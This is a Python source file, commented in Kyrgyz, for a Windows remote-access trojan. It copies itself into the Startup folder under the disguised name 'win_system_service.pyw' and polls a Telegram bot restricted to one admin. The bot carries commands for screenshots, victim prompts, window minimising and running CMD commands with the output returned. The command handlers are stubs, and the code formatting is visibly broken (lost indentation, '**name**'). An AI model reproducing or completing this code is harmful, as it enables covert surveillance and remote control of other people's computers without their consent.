# Керектуу китепканаларды жүктөп алабыз.

# Бул жакта файлдар, интернет, Telegram бот жана башка нерселер колдонулат.

import os, sys, threading, time, telebot, mss, shutil, ctypes, socket, subprocess

# os библиотекасы файлдар менен иштоо учун керек, sys библиотекасы пайтон интерпретатору менен жана системалык параметрлер менен иштоо учун керек, threading библиотекасы бир учурдв бир нече поток менен иштоо учун керек, 

# Бот кимге баш ийерин ушул жерден билет, токен айди бул боттун цифровой отпечатогу, админ айди бул ботту ачкан адамдын телеграм айдиси, биздин учурда бот бизге гана жооп беруу учун керек, time болсо убакыт менен, telebot бул телеграм бот менен иштоо учун же кошуу(создание) учун, mss библиотекасы скриншот кылуу учун, shutil бул папка жана файлдар менен иштоо, ctypes бул пайтонго виндовсдун системалык библиотекаларын чакырууга жол берет, socket бул интернетге чыгууга жардам берет, subprocess бул пайтондун башка программаларды жана командаларды аткаруу.

TOKEN = '...'
ADMIN_ID = ...

# Колдонуучунун AppData папкасын алабыз.

# Кийин автоподключенияга кошуу учун керек.

user_path = os.environ.get('APPDATA')
startup_folder = os.path.join(user_path, r'Microsoft\Windows\Start Menu\Programs\Startup')
current_file = os.path.realpath(**file**)

# Интернет барбы же жокпу текшерет.

# Эгер интернет жок болсо бот иштей албайт.

def is_connected():
try:
socket.create_connection(("8.8.8.8", 53), timeout=3)
return True
except:
return False

# Программаны Startup папкасына көчүрөт.

# Ошондо Windows күйгөндө өзү эле ачылып калат.

def install():
target = os.path.join(startup_folder, 'win_system_service.pyw')
if current_file != target:
try:
shutil.copy2(current_file, target)
except:
pass

# Негизги боттун цикли.

# Интернет чыкканча күтүп турат, анан Telegram менен туташат.

def run_bot():
while True:
if not is_connected():
time.sleep(20)
continue

```
    try:
        bot = telebot.TeleBot(TOKEN)

        # Убактылуу файлдар үчүн TEMP папкасы.
        temp = os.environ.get('TEMP')

        # Скриншот ушул жерге сакталат.
        scr_path = os.path.join(temp, 'sys_cache_v15.png')

        # Бот боттун админине эле жооп берет.
        @bot.message_handler(func=lambda m: m.from_user.id == ADMIN_ID)
        def handle(m):
            t = m.text.lower()

            # Экранды скрин кылып жөнөтөт.
            if t == '/screen':
                pass

            # Колдонуучуга терезе чыгарып жооп алат.
            # Жооп кайра обратный жооп жиберилет.
            elif t.startswith('/text '):
                pass

            # Бардык ачык окналарды свернуть кылат.
            elif t == '/svernut':
                pass

            # CMD командалврын аткарат.
            # Натыйжасын Telegram аркылуу жөнөтөт.
            elif t.startswith('/cmd '):
                pass

        # Боттун билдирүүлөрдү күтүп туруусу.
        bot.infinity_polling(timeout=90)

    except:
        # Ката же чыкса бир аз күтүп кайра запуск кылат.
        time.sleep(10)
```

# Программа түз ачылганда ушул бөлүк иштейт.

if **name** == "**main**":

```
# Бир эле экземпляр иштесин деген жөнөкөй текшерүү.
import tempfile
lock_file = os.path.join(tempfile.gettempdir(), "bot_single.lock")
# Бул жерде программа атайын lock файл түзүүгө аракет кылат. Адегенде файл мурда түзүлгөнбү деп текшерет, эгер бар болсо өчүрүп салат. Андан кийин жаңы файл ачып анын ичине "running" деген жазууну жазат. Мунун максаты программа иштеп жатканын белгилөө болушу мүмкүн. Эгер файлды өчүрүүдө же түзүүдө кандайдыр бир ката чыкса (мисалы папкага жетүү мүмкүн болбосо же уруксат жетишпесе), программа андан ары иштебестен дароо жабылат. Жалпысынан бул бөлүк программа башталганда убактылуу белгилөөчү файл түзүп коюу үчүн жазылган окшойт.
try:
    if os.path.exists(lock_file):
        os.remove(lock_file)

    f = open(lock_file, 'w')
    f.write("running")

except:
    sys.exit()

# Орнотуу жана ботту иштетүү.
install()
run_bot()
```
